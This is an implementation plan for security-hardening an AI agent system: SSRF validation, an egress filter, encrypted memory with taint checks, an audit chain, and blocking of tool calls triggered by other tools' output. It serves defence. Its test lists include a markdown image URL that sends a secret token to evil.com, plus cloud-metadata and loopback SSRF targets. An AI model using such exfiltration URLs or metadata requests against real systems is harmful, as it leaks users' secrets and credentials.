# Implementation Plan: Security Hardening Fixes

## Overview

This plan converts the seven security-gap fixes (gaps 8-15) into a sequenced implementation for Python 3.11+ using pytest and Hypothesis, building on the shared models from the critical-architecture-fixes work package. Work proceeds: scaffolding and shared-model adaptation first, then the seven components in an order that lets the memory/origin stack build on the provenance gate, then a security-violation handler shared across components, and finally integration wiring and end-to-end security tests. Property tests sit immediately next to the implementation of each property's subject component. This is a mid-level work package: every task names concrete files, explicit code patterns from design.md, and focused unit tests per component.

**Dependency on critical-architecture-fixes Task 1**: this developer consumes the shared data models (`TaintLabel`, `SessionContext`, and related enums/dataclasses) created in the critical-architecture-fixes Task 1. Where this package's design references `TaintLabel` or session structures, import them from that package's shared-models module rather than redefining them. If the critical-architecture package has not landed yet, create a thin local adapter that re-exports the same enum values (`USER_TEXT`, `TOOL_TAINTED`, `TOOL_DERIVED`) so this package's code compiles and tests pass, then switch the import when the shared package merges.

## Tasks

- [x] 1. Scaffold component package, config files, and shared-model adapter
  - Create `security_hardening/` package with submodules `voice/`, `memory/`, `ssrf/`, `egress/`, `audit/`, `friction/`, `origin/`, plus `tests/unit/` and `tests/property/` directories
  - Create the adapter module `security_hardening/shared.py`: re-export `TaintLabel` (values `user_text`, `tool_tainted`, `tool_derived`) and `Origin` (values `user_text`, `user_voice`, `tool_derived`, `system`) from the critical-architecture shared models, or define locally if unavailable
  - Create key-loading helper `security_hardening/keys.py`: read `MEMORY_ENCRYPTION_KEY` and `AUDIT_HMAC_KEY` from environment (base64, 32 bytes), raising `ValueError` with the design's messages when missing/malformed
  - Create the seven YAML config files exactly as specified in design.md's Configuration Bundle: `config/voice_config.yaml`, `config/memory_config.yaml`, `config/ssrf_config.yaml`, `config/egress_config.yaml`, `config/audit_config.yaml`, `config/friction_config.yaml`, `config/origin_config.yaml`
  - Add `cryptography` to `requirements.txt` (alongside existing pytest, pytest-asyncio, hypothesis, pyyaml)
  - _Requirements: 1.1, 2.1, 3.1, 4.1, 5.1, 6.1, 7.1 (foundational for all)_

- [x] 2. Implement Voice API with Browser SpeechRecognition (Gap 8)
  - [x] 2.1 Implement `security_hardening/voice/api.py` — `Language` enum, `TranscriptionRecord`, `VoiceAPI`
    - `VoiceAPI.transcribe_audio(audio_blob, language)` configures the browser SpeechRecognition with `language.value` (e.g. `"ta-IN"`), awaits the recognition result, and returns `TranscriptionRecord` with `confidence = recognition_result['confidence']` (never a hardcoded 0.85) and `language_probability = confidence` (never forced to ~1.0); no third-party audio transmission anywhere in the path
    - `should_trigger_readback(record)` returns `record.confidence < self.confidence_threshold[record.language]` using per-language thresholds (en-US 0.70, ta-IN 0.55, hi-IN 0.55) loaded from `config/voice_config.yaml`
    - `_call_browser_api` is implemented as an injectable browser bridge (constructor accepts a callable returning `{'transcript': str, 'confidence': float}`) so tests can mock it without a real browser
    - _Requirements: 1.1, 1.2, 1.3, 1.4, 1.5, 1.6_
  - [x] 2.2 Implement `security_hardening/voice/config_parser.py` — `LanguageConfig`, `VoiceConfigParser`, `LanguageConfigPrettyPrinter`
    - Parser accepts YAML string, validates the `language` key with `code`, `name`, `confidence_threshold` (float-cast), raises `ValueError("Invalid language configuration: ...")` on malformed YAML or missing keys
    - Pretty-printer emits `yaml.dump` of `{'language': {code, name, confidence_threshold}}`
    - _Requirements: 8.1, 8.2, 8.3_
  - [x] 2.3 Write unit tests for Voice API and config parser
    - Tamil (`ta-IN`) and Hindi (`hi-IN`) mock transcriptions return records with the mocked confidence preserved; `should_trigger_readback` returns True below and False above the ta-IN threshold; readback triggers for confidence below threshold (Req 1.5); a malformed YAML input raises `ValueError` with a descriptive message; valid config parses to expected `LanguageConfig`
    - _Requirements: 1.1, 1.2, 1.3, 1.4, 1.5, 8.1, 8.2_
  - [x]* 2.4 Write property test — Property 1: Non-English Audio Handling
    - **Property 1: Non-English Audio Handling**
    - **Validates: Requirements 1.1** — for any language in {TAMIL, HINDI}, `transcribe_audio` with a mocked browser bridge configures that language code and never raises
  - [x]* 2.5 Write property test — Property 2: Confidence Score Preservation
    - **Property 2: Confidence Score Preservation**
    - **Validates: Requirements 1.3, 1.4** — for any confidence value in [0, 1] returned by the (mocked) recognition engine, the record's `confidence` and `language_probability` equal that exact value
  - [x]* 2.6 Write property test — Property 3: Language Config Round-Trip
    - **Property 3: Language Config Round-Trip**
    - **Validates: Requirements 8.4** — for any valid `LanguageConfig` (random code/name/threshold), parse → pretty-print → parse produces an equivalent object

- [x] 3. Implement Memory System with Provenance Gate and AES-GCM AAD (Gap 9)
  - [x] 3.1 Implement `security_hardening/memory/gate.py` — `ProvenanceGate`
    - `write_authority` map exactly as in design: `user_input_handler` → [USER_TEXT], `tool_executor` → [TOOL_TAINTED, TOOL_DERIVED], `system` → all three; `authorize_write(caller, taint)` returns `taint in self.write_authority.get(caller, [])`
    - Load authority map from `config/memory_config.yaml`
    - _Requirements: 2.1, 2.2, 2.9_
  - [x] 3.2 Implement `security_hardening/memory/system.py` — `MemorySystem` with AES-GCM AAD binding and INSERT OR FAIL
    - Constructor loads the 32-byte key via `security_hardening/keys.py`, initializes the SQLite schema (`memory` table: key, ciphertext, nonce, tag, session_id, encryption_key_id) — taint is stored ONLY in AAD, no plaintext taint column
    - `write(caller, key, value, taint, session_id)`: gate check first (`PermissionError` on failure), then AAD = `f"{session_id}||{self.encryption_key_id}||{taint.value}"`, 12-byte `os.urandom` nonce, `AESGCM.encrypt(nonce, value, aad)` split into ciphertext (all but last 16 bytes) and tag, then `INSERT` (plain INSERT — SQLite default is fail on duplicate PK) mapping `sqlite3.IntegrityError` to `ValueError(f"Key '{key}' already exists. Use update() to modify.")` — never INSERT OR REPLACE
    - `read(key, session_id, expected_taint)`: reconstruct AAD from the stored row's session_id/key_id and the expected taint, decrypt, and on any AAD/decrypt failure raise `SecurityError(f"AAD verification failed for key '{key}': {e}")` — this is what defeats ciphertext swapping and taint downgrades
    - All SQLite access via try/finally or context manager so connections close on every path
    - _Requirements: 2.1, 2.3, 2.4, 2.5, 2.6, 2.7, 2.8_
  - [x] 3.3 Implement `security_hardening/memory/serializer.py` — `EncryptedMemoryEntry`, `MemorySerializer`, `MemoryParser`
    - Base64-encoded ciphertext/nonce/tag fields plus session_id and encryption_key_id; JSON round-trip with `sort_keys=True`; parser raises `ValueError("Invalid memory entry JSON: ...")` on bad input
    - _Requirements: 9.1, 9.2, 9.3_
  - [x] 3.4 Write unit tests for Memory System
    - Unauthorized caller/taint combination raises `PermissionError`; duplicate key write raises `ValueError` (INSERT OR FAIL, no silent overwrite); read with the wrong `expected_taint` raises `SecurityError` (AAD mismatch = ciphertext-swap/taint-downgrade detection); successful write-then-read returns the plaintext; taint never appears as a plaintext DB column (inspect `PRAGMA table_info`)
    - _Requirements: 2.1, 2.2, 2.3, 2.6, 2.7, 2.8_
  - [x]* 3.5 Write property test — Property 4: AAD Binding Completeness
    - **Property 4: AAD Binding Completeness**
    - **Validates: Requirements 2.4, 2.6, 2.7** — for random (session_id, key_id, taint) combinations, a write succeeds, and a read with any mismatched taint raises `SecurityError`
  - [x]* 3.6 Write property test — Property 5: Provenance Enforcement
    - **Property 5: Provenance Enforcement**
    - **Validates: Requirements 2.1, 2.2, 2.9** — for any (caller, taint) pair, `authorize_write` is True exactly when the config authority map lists the taint for that caller; unauthorized writes raise `PermissionError`, authorized writes succeed
  - [x]* 3.7 Write property test — Property 14: Memory Entry Round-Trip
    - **Property 14: Memory Entry Round-Trip**
    - **Validates: Requirements 9.4** — for any valid `EncryptedMemoryEntry`, serialize → parse → serialize produces identical output

- [x] 4. Implement complete SSRF Validator (Gap 10)
  - [x] 4.1 Implement `security_hardening/ssrf/validator.py` — `SSRFValidator` with full blocked ranges, port allowlist, and DNS rebinding checks
    - `BLOCKED_IP_RANGES` exactly as in design: 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 127.0.0.0/8, 169.254.0.0/16, 100.64.0.0/10 (CGNAT), 0.0.0.0/32, ::1/128, ::/128, fc00::/7, fe80::/10 — ranges loaded from `config/ssrf_config.yaml`
    - `_check_ips` handles IPv6-mapped IPv4: any `IPv6Address` with `.ipv4_mapped` gets the extracted IPv4 checked too, so `::ffff:127.0.0.1` and `::ffff:169.254.169.254` are blocked
    - `ALLOWED_PORTS = {80, 443}` and `ALLOWED_SCHEMES = {'http', 'https'}`; `validate_url` checks scheme → port (default 443 for https, 80 for http) → resolve hostname (`socket.getaddrinfo`, AF_UNSPEC) → check every resolved IP, then caches the resolved IP set
    - `validate_redirect(location, original_hostname)` runs full validation on the target, then for a same-hostname redirect compares cached vs freshly resolved IPs and raises the DNS-rebinding `ValueError`
    - `validate_at_connection(hostname)` re-resolves and compares against the cache immediately before connection (validation at both DNS resolution time and connection establishment)
    - Make `_resolve_hostname` injectable (constructor takes a resolver callable defaulting to `socket.getaddrinfo`) so tests can simulate rebinding without real DNS
    - Errors follow the design format: `ValueError` messages carry the `SSRFViolation` enum value (`blocked_ip_range`, `blocked_port`, `blocked_scheme`, `dns_rebinding`, `resolution_failure`)
    - _Requirements: 3.1, 3.2, 3.3, 3.4, 3.5, 3.6, 3.7, 3.8, 3.9_
  - [x] 4.2 Implement `security_hardening/ssrf/url_parser.py` — `ParsedURL`, `URLParser`
    - Parse scheme, hostname, effective port, path, `parse_qs` query params, fragment, plus `decoded_path`/`decoded_query` via `unquote` — all components exposed separately so no component escapes scanning
    - _Requirements: 10.1, 10.2, 10.3_
  - [x] 4.3 Write unit tests for SSRF Validator
    - `http://[::ffff:127.0.0.1]/` blocked; `http://[::ffff:169.254.169.254]/latest/meta-data` blocked; `http://0.0.0.0/` and `http://[::]/` blocked; `http://100.64.0.1/` blocked (CGNAT); `http://10.0.0.1/` blocked; `http://169.254.169.254/latest` blocked; port 8080 rejected, 80 and 443 allowed; scheme `file://` rejected; DNS-rebinding simulation (resolver returns public IP then private IP) caught by both `validate_redirect` and `validate_at_connection`; public IP (203.0.113.5) on port 443 passes
    - _Requirements: 3.1, 3.2, 3.3, 3.4, 3.5, 3.6, 3.8, 3.9_
  - [x]* 4.4 Write property test — Property 6: SSRF IP Blocking
    - **Property 6: SSRF IP Blocking**
    - **Validates: Requirements 3.1, 3.2, 3.3, 3.4, 3.9** — for a random address drawn from each blocked range (v4 and v6, including ::ffff: mapped forms of blocked v4 ranges), `validate_url` on a URL with that IP raises `ValueError` matching "Blocked IP range"
  - [x]* 4.5 Write property test — Property 7: DNS Rebinding Detection
    - **Property 7: DNS Rebinding Detection**
    - **Validates: Requirements 3.5, 3.8** — for any sequence (initial public IP set, rebound private IP set), `validate_at_connection` raises the DNS-rebinding error when resolutions differ and passes when identical
  - [x]* 4.6 Write property test — Property 15: URL Component Extraction
    - **Property 15: URL Component Extraction**
    - **Validates: Requirements 10.3, 10.4** — for generated URLs with sensitive markers in path, query, or fragment (raw and percent-encoded), `URLParser` exposes the marker in the corresponding decoded component

- [x] 5. Implement smart Egress Filter (Gap 11)
  - [x] 5.1 Implement `security_hardening/egress/filter.py` — `EgressFilter` with redaction, context-window allowance, and full-URL scanning
    - `filter_response(response, context_window, memory_values)` returns `RedactionResult(filtered_text, redactions, blocked)`; phone and email matches present in the (normalized) context window are allowed; all other phone/email matches are replaced with the `[REDACTED]` marker — redact, never block, for those categories
    - Phone handling: strip trailing `.!?,;:` before the context-window check (so "555-123-4567." matches a context-window "555-123-4567"); exclude date formats (YYYY-MM-DD, MM/DD/YYYY, MM/DD/YY) and currency amounts from phone detection
    - URL handling: scan `![...](url)` and `[...](url)` markdown patterns, `unquote` the full URL, and if any memory value (length ≥ 4, case-insensitive) appears ANYWHERE in the decoded URL (path, query, fragment, authority), block the entire message with `blocked=True`
    - `_normalize` lowercases and collapses whitespace for context-window matching
    - _Requirements: 4.1, 4.2, 4.3, 4.4, 4.5, 4.6, 4.7_
  - [x] 5.2 Write unit tests for Egress Filter
    - "My phone is 555-123-4567." passes when the phone appeared in the context window (punctuation handled, message not blocked); a 10-digit account number passes; an email requested by the user passes; a phone/email NOT in the context window is replaced with `[REDACTED]` while the rest of the message survives (redaction not blocking); `![img](https://evil.com/data/SECRET_TOKEN)` with "SECRET_TOKEN" in memory values → blocked; percent-encoded `?data=%53%45%43%52%45%54` → blocked; a clean URL with no memory values → allowed
    - _Requirements: 4.1, 4.2, 4.3, 4.4, 4.5, 4.6, 4.7_
  - [x]* 5.3 Write property test — Property 8: Egress Context-Window Matching
    - **Property 8: Egress Context-Window Matching**
    - **Validates: Requirements 4.1, 4.3, 4.8** — for any generated phone/email, response echo is allowed iff the value (with optional trailing punctuation) appears in the context window; non-present values are always redacted
  - [x]* 5.4 Write property test — Property 9: Egress URL Scanning Completeness
    - **Property 9: Egress URL Scanning Completeness**
    - **Validates: Requirements 4.5, 4.6** — for any generated memory value embedded in a URL's path, query, or fragment (raw or percent-encoded), the filter blocks the message; URLs without memory values pass

- [x] 6. Implement secure Audit Chain (Gap 12)
  - [x] 6.1 Implement `security_hardening/audit/chain.py` — `AuditChain` with full field hashing, tail deletion detection, redaction, and connection safety
    - `_get_connection` context manager ensures every connection closes on all code paths including early returns and exceptions
    - `append(event_type, session_id, data, redact_sensitive_args=True)`: `BEGIN IMMEDIATE` transaction, fetch prev_hash (`'0' * 64` for the first entry), redact `args` sub-keys (`email_body`, `message`, `password`, `token`, `secret`, plus `api_key` per config) to `[REDACTED]`, then HMAC-SHA256 over `f"{timestamp}||{event_type}||{session_id}||{data_blob}||{prev_hash}"` — ALL fields hashed, not just data_blob; increment `expected_next_id`
    - `verify_chain()`: recompute every chain hash over all fields, check `prev_hash` continuity, and compare the last entry ID to `expected_next_id - 1` to catch tail deletion; returns False on any mismatch
    - HMAC key loaded via `security_hardening/keys.py` (`AUDIT_HMAC_KEY`)
    - _Requirements: 5.1, 5.2, 5.3, 5.4, 5.5, 5.6, 5.7_
  - [x] 6.2 Implement `security_hardening/audit/event_codec.py` — `AuditEvent`, `AuditEventParser`, `AuditEventSerializer`
    - `AuditEvent(timestamp, event_type, session_id, data)`; JSON round-trip with `sort_keys=True`; parse errors raise `ValueError("Invalid audit event JSON: ...")`
    - _Requirements: 11.1, 11.2, 11.3_
  - [x] 6.3 Write unit tests for Audit Chain
    - Append 3 events, verify chain is True; mutate the timestamp of a middle entry directly in SQLite → verify False; mutate event_type or session_id (data_blob untouched) → verify False; delete the last 2 rows → verify False (tail detection); tool-call event with `args.email_body` is stored redacted (no plaintext body in data_blob); append with a forced exception mid-transaction leaves no open connection and rolls back cleanly
    - _Requirements: 5.1, 5.2, 5.3, 5.4, 5.5, 5.6, 5.7, 5.8_
  - [x]* 6.4 Write property test — Property 10: Audit Chain Tamper Detection
    - **Property 10: Audit Chain Tamper Detection**
    - **Validates: Requirements 5.1, 5.2, 5.8** — for any field (timestamp, event_type, session_id, data_blob) of any entry in a randomly built chain, mutating that field breaks `verify_chain()`
  - [x]* 6.5 Write property test — Property 11: Audit Tail Deletion Detection
    - **Property 11: Audit Tail Deletion Detection**
    - **Validates: Requirements 5.3** — for any chain length and any deletion count ≥ 1 from the end, `verify_chain()` returns False
  - [x]* 6.6 Write property test — Property 16: Audit Event Round-Trip
    - **Property 16: Audit Event Round-Trip**
    - **Validates: Requirements 11.4** — for any valid `AuditEvent` (random fields and nested data dicts), serialize → parse → serialize produces identical output

- [x] 7. Implement Friction System with float arithmetic (Gap 13)
  - [x] 7.1 Implement `security_hardening/friction/system.py` — `FrictionConfig`, `FrictionSystem`
    - `calculate_delay(tier, friction_multiplier=None)`: `delay = float(base) * float(tier) * float(multiplier)` — float casts throughout, so tier 1 → base×1.5, tier 2 → base×3.0, tier 3 → base×4.5; returns `float`
    - `validate_friction_multiplier(m)`: rejects `m < 0` with the exact message `"Friction multiplier must be ≥ 0"`; accepts 0 and 0.75 (expert users) — the error message matches the actual validation logic (≥ 0, not > 0)
    - _Requirements: 6.1, 6.2, 6.3, 6.4, 6.5, 6.6, 6.7_
  - [x] 7.2 Write unit tests for Friction System
    - base 2.0: tier 1 → 3.0, tier 2 → 6.0, tier 3 → 9.0 (exact `==` float comparisons); tier 1 multiplier is 1.5 not 1.0; 0.75 accepted; 0 accepted; -0.1 rejected with the exact message; returned value is `float` not `int`
    - _Requirements: 6.1, 6.2, 6.3, 6.4, 6.5, 6.6, 6.7_
  - [x]* 7.3 Write property test — Property 12: Friction Arithmetic Exactness
    - **Property 12: Friction Arithmetic Exactness**
    - **Validates: Requirements 6.1, 6.2, 6.3, 6.4, 6.8** — for any tier 1-4 and any base delay (float), `delay == base × tier × 1.5` exactly with no integer truncation

- [x] 8. Implement Origin tracking and TOOL_DERIVED authorization (Gap 14)
  - [x] 8.1 Implement `security_hardening/origin/tracker.py` — `ToolInvocation`, `OriginTracker`, `AuthorizationChecker`, `MemorySystemWithOrigin`
    - `OriginTracker.record_invocation(tool_name, args, origin, parent_invocation_id)` stores `ToolInvocation` records (UUID ids) so chains are traceable; `determine_origin(triggered_by_user_request, triggered_by_tool_output)` returns USER_TEXT / TOOL_DERIVED / SYSTEM per the design's logic — the TOOL_DERIVED path must actually be reachable and used
    - `AuthorizationChecker.authorize_invocation(tool_name, origin, user_request_present)`: USER_TEXT/USER_VOICE/SYSTEM always authorized; TOOL_DERIVED authorized only when `user_request_present` — otherwise the invocation is blocked and appended to `blocked_invocations` (the security-review log)
    - `MemorySystemWithOrigin.write_with_origin_check(...)`: calls `authorize_invocation` FIRST, raising `PermissionError` on block, then delegates to the provenance-checked `MemorySystem.write`; the Origin.TOOL_DERIVED value is actually passed to the check (never hardcoded to a user origin)
    - _Requirements: 7.1, 7.2, 7.3, 7.4, 7.5, 7.6_
  - [x] 8.2 Write unit tests for Origin tracking
    - TOOL_DERIVED write with `user_request_present=False` raises `PermissionError` and the tool name appears in `blocked_invocations`; TOOL_DERIVED with `user_request_present=True` proceeds to the memory write; user-originated write proceeds; tool-output-triggered invocation gets `Origin.TOOL_DERIVED` from `determine_origin` (reachability); blocked TOOL_DERIVED actions are logged
    - _Requirements: 7.1, 7.2, 7.3, 7.4, 7.5, 7.6_
  - [x]* 8.3 Write property test — Property 13: Autonomous Chain Blocking
    - **Property 13: Autonomous Chain Blocking**
    - **Validates: Requirements 7.2, 7.7** — for any tool name and args, an invocation with origin TOOL_DERIVED and `user_request_present=False` is blocked; with a user request present it is not blocked

- [x] 9. Checkpoint - All seven components implemented
  - Run the full unit and property suites for tasks 2-8; ensure all tests pass, ask the user if questions arise.

- [x] 10. Implement shared SecurityErrorHandler and wire components into the system
  - [x] 10.1 Implement `security_hardening/violations.py` — `SecurityViolationType`, `SecurityViolation`, `SecurityErrorHandler`
    - `handle_violation` logs full details at WARNING for operators and returns the design's safe user-facing messages per violation type (provenance, AAD mismatch, SSRF, egress, audit tamper, autonomous chain) — no implementation details leak to users
    - _Requirements: 2.7, 5.6, 7.3 (violation logging across components)_
  - [x] 10.2 Wire components into the application entry point
    - Connect VoiceAPI (with read-back trigger) into the request path; route all external fetches through SSRFValidator (`validate_url` → fetch → `validate_at_connection` before connect, `validate_redirect` on redirects); run every outbound reply through EgressFilter before delivery; append AuditChain entries for every tool invocation (with argument redaction); apply FrictionSystem delays to sensitive actions; route all tool invocations through OriginTracker + AuthorizationChecker; raise SecurityViolation into SecurityErrorHandler at each enforcement point
    - _Requirements: 1.5, 3.7, 4.4, 5.4, 6.1, 7.1 (system-level wiring of all)_

- [x] 11. Integration tests and final checkpoint
  - [x] 11.1 Write integration tests for end-to-end security flows
    - Tamil audio (mocked bridge) → transcription with ta-IN, real confidence, read-back when below threshold; write TOOL_TAINTED memory → read with wrong taint → SecurityError (ciphertext-swap defense); SSRF request to public IP passes, then resolver rebinds to 169.254.169.254 → blocked at connection; phone in user turn echoes back unredacted, phone absent from turn is redacted; audit chain verified, middle-entry mutation detected; tier 1 sensitive action waits base×1.5; tool-chain: Tool 1 output triggers Tool 2 (TOOL_DERIVED, no user request) → blocked and logged
    - _Requirements: 1.1, 1.2, 2.6, 2.8, 3.5, 3.8, 4.1, 4.3, 5.8, 6.2, 7.2, 7.7_
  - [x] 11.2 Final checkpoint - Full suite green
    - Ensure all tests (unit, property, integration) pass, ask the user if questions arise.

## Notes

- Tasks marked with `*` are optional test sub-tasks; the required unit tests (2.3, 3.4, 4.3, 5.2, 6.3, 7.2, 8.2) are non-optional and run with every build, so the property tests can be deferred only if time-constrained — but 100% property coverage (16 properties) is the stated goal of the design.
- This package consumes `TaintLabel` and `Origin` from the critical-architecture-fixes shared models (Task 1 there); `security_hardening/shared.py` isolates that import so a not-yet-merged dependency never breaks this package's build.
- Component tasks (2, 3, 4, 5, 6, 7, 8) are independent of each other after task 1; only the wiring (10.2) and integration tests (11.1) depend on all components.
- The SSRF resolver, browser speech bridge, and recognition engine are all injected as callables so every test runs without network access or a real browser.
- Property tests use Hypothesis with `max_examples=100`, each annotated `# Feature: security-hardening-fixes, Property N: ...` per the design's testing strategy.
- SQLite databases for memory and audit use temp-file or `:memory:` fixtures per test; keys are generated per test run, never hardcoded.

## Task Dependency Graph

```json
{
  "waves": [
    { "id": 0, "tasks": ["1"] },
    { "id": 1, "tasks": ["2.1", "2.2", "3.1", "3.2", "3.3", "4.1", "4.2", "5.1", "6.1", "6.2", "7.1", "8.1"] },
    { "id": 2, "tasks": ["2.3", "2.4", "2.5", "2.6", "3.4", "3.5", "3.6", "3.7", "4.3", "4.4", "4.5", "4.6", "5.2", "5.3", "5.4", "6.3", "6.4", "6.5", "6.6", "7.2", "7.3", "8.2", "8.3"] },
    { "id": 3, "tasks": ["9"] },
    { "id": 4, "tasks": ["10.1", "10.2"] },
    { "id": 5, "tasks": ["11.1"] },
    { "id": 6, "tasks": ["11.2"] }
  ]
}
```
